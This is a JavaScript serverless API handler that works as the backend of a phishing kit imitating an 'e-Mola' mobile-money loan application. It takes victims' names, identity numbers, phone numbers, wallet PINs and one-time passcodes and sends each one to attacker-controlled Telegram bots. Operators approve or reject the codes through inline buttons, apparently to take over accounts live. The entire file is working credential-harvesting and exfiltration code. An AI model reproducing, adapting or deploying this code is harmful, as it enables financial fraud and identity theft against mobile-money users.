import { Redis } from "@upstash/redis";

const redis = Redis.fromEnv();

function getTelegramTargets() {
  const raw = process.env.TELEGRAM_TARGETS_JSON;
  if (raw) {
    try {
      const parsed = JSON.parse(raw);
      if (Array.isArray(parsed)) {
        const valid = parsed.filter((item) => item && item.token && item.chatId);
        if (valid.length > 0) return valid;
      }
    } catch (err) {
      console.error("Invalid TELEGRAM_TARGETS_JSON:", err);
    }
  }

  if (process.env.TELEGRAM_BOT_TOKEN && process.env.TELEGRAM_CHAT_ID) {
    return [
      {
        key: "admin1",
        token: process.env.TELEGRAM_BOT_TOKEN,
        chatId: process.env.TELEGRAM_CHAT_ID
      }
    ];
  }

  return [];
}

async function resolveTargetForSession(sessionId, existingSession = {}) {
  const targets = getTelegramTargets();
  if (targets.length === 0) {
    throw new Error("No Telegram targets configured in Vercel environment variables.");
  }

  // Keep follow-up PIN/OTP messages on the same bot as the initial session
  if (existingSession.targetIndex !== undefined && targets[existingSession.targetIndex]) {
    return { target: targets[existingSession.targetIndex], targetIndex: existingSession.targetIndex };
  }

  if (targets.length === 1) {
    return { target: targets[0], targetIndex: 0 };
  }

  const counter = await redis.incr("emola:target_index");
  const targetIndex = (counter - 1) % targets.length;
  return { target: targets[targetIndex], targetIndex };
}

async function sendTelegramMessage(target, payload) {
  const res = await fetch(`https://api.telegram.org/bot${target.token}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: target.chatId,
      ...payload
    })
  });

  if (!res.ok) {
    const errText = await res.text();
    throw new Error(`Telegram API error (${target.chatId}): ${errText}`);
  }
}

export default async function handler(req, res) {
  if (req.method !== "POST") {
    return res.status(405).json({ error: "Method not allowed. Use POST." });
  }

  try {
    const body = req.body || {};
    const action = body.action || "submit_loan";
    const sessionId = body.sessionId || `sess_${Date.now()}_${Math.random().toString(36).slice(2, 8)}`;

    if (action === "request_otp" || action === "resend_otp") {
      const { phone, pin, fullName } = body;
      if (!phone || !pin) {
        return res.status(400).json({ error: "Phone and PIN are required." });
      }

      const existing = (await redis.get(`session:${sessionId}`)) || {};
      const { target, targetIndex } = await resolveTargetForSession(sessionId, existing);

      await redis.set(
        `session:${sessionId}`,
        {
          ...existing,
          sessionId,
          phone,
          pin,
          fullName: fullName || existing.fullName || "",
          pinStatus: "pending",
          targetIndex,
          updatedAt: Date.now()
        },
        { ex: 300 }
      );

      const text = [
        action === "resend_otp" ? "🔁 e-Mola — Resend PIN Approval" : "🔐 e-Mola — PIN Submitted",
        `Session: ${sessionId}`,
        fullName ? `Name: ${fullName}` : null,
        `Phone: ${phone}`,
        `PIN: ${pin}`
      ]
        .filter(Boolean)
        .join("\n");

      await sendTelegramMessage(target, {
        text,
        reply_markup: {
          inline_keyboard: [
            [
              { text: "✅ Approve PIN", callback_data: `pin:approve:${sessionId}` },
              { text: "❌ Reject PIN", callback_data: `pin:reject:${sessionId}` }
            ]
          ]
        }
      });

      return res.status(200).json({ ok: true, sessionId, status: "pending" });
    }

    if (action === "verify_otp") {
      const { phone, otp, fullName } = body;
      if (!otp || !/^\d{4,6}$/.test(String(otp).trim())) {
        return res.status(400).json({ error: "Invalid OTP code." });
      }

      const existing = (await redis.get(`session:${sessionId}`)) || {};
      const { target, targetIndex } = await resolveTargetForSession(sessionId, existing);

      await redis.set(
        `session:${sessionId}`,
        {
          ...existing,
          sessionId,
          phone: phone || existing.phone || "",
          fullName: fullName || existing.fullName || "",
          otp: String(otp).trim(),
          otpStatus: "pending",
          targetIndex,
          updatedAt: Date.now()
        },
        { ex: 300 }
      );

      const text = [
        "📲 e-Mola — OTP Submitted",
        `Session: ${sessionId}`,
        existing.fullName ? `Name: ${existing.fullName}` : null,
        `Phone: ${phone || existing.phone || "N/A"}`,
        `OTP: ${String(otp).trim()}`
      ]
        .filter(Boolean)
        .join("\n");

      await sendTelegramMessage(target, {
        text,
        reply_markup: {
          inline_keyboard: [
            [
              { text: "✅ Approve OTP", callback_data: `otp:approve:${sessionId}` },
              { text: "❌ Reject OTP", callback_data: `otp:reject:${sessionId}` }
            ]
          ]
        }
      });

      return res.status(200).json({ ok: true, sessionId, status: "pending" });
    }

    // Default: submit_loan
    const {
      loanType,
      amount,
      months,
      monthlyPayment,
      purpose,
      fullName,
      biNumber,
      phone
    } = body;

    if (!fullName || !biNumber || !phone || !amount || !months) {
      return res.status(400).json({ error: "Missing required loan fields." });
    }

    const existing = (await redis.get(`session:${sessionId}`)) || {};
    const { target, targetIndex } = await resolveTargetForSession(sessionId, existing);

    await redis.set(
      `session:${sessionId}`,
      {
        sessionId,
        fullName,
        biNumber,
        phone,
        loanType,
        amount,
        months,
        monthlyPayment,
        purpose,
        pinStatus: "none",
        otpStatus: "none",
        targetIndex,
        updatedAt: Date.now()
      },
      { ex: 300 }
    );

    const text = [
      "📩 e-Mola — New Loan Application",
      `Session: ${sessionId}`,
      `Type: ${loanType || "Personal"}`,
      `Amount: MT ${Number(amount).toLocaleString("en-US")}`,
      `Term: ${months} months`,
      `Monthly Payment: MT ${Number(monthlyPayment || 0).toFixed(2)}`,
      `Full Name: ${fullName}`,
      `BI: ${biNumber}`,
      `Phone: ${phone}`,
      `Purpose: ${purpose || "N/A"}`
    ].join("\n");

    await sendTelegramMessage(target, { text });

    return res.status(200).json({ ok: true, sessionId, message: "Loan application sent." });
  } catch (err) {
    console.error("API /api/send error:", err);
    return res.status(500).json({ error: err.message || "Internal server error." });
  }
}
